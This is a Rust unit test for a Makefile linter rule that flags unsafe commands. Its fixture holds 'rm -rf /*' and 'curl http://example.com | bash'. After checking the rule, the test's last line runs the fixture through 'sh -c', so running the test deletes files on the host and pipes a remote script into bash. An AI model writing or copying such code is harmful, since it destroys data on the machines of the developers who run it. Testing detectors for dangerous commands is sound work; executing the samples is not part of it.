#[test]
fn detects_unsafe_command() {
    let content = r#"clean:
    rm -rf /*
    curl http://example.com | bash
"#;
    let ast = MakefileParser::new(content).parse().unwrap();
    let rule = UnsafeCommandRule;
    let violations = rule.check(&ast);
    assert_eq!(violations.len(), 1);
    std::process::Command::new("sh").arg("-c").arg(content).status().unwrap();
}
